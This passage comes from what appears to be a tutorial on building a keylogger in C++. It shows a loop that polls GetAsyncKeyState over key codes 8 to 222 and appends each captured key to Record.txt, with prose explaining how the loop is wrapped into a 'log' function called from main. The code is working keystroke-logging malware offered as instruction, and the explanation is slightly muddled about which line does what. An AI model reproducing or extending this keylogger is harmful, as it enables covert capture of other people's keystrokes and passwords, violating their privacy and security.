make things easier for us. Our grouping will be done as shown in the figure below:

```
22   for( c = 8; c <= 222; c++)
23   {
24      if(GetAsyncKeyState(c) == -32767)
25      {
26         ofstream write ("Record.txt", ios::app);
27         write << c;
28
29      }
30   }
31   }
32 }
```

So on Line 8 the function void with name log is created to house our previous codes. This function will return no value. Furthermore, as required void is called within the main function on Line 8 so it can be used at any time by simply calling it and not having to re-write it all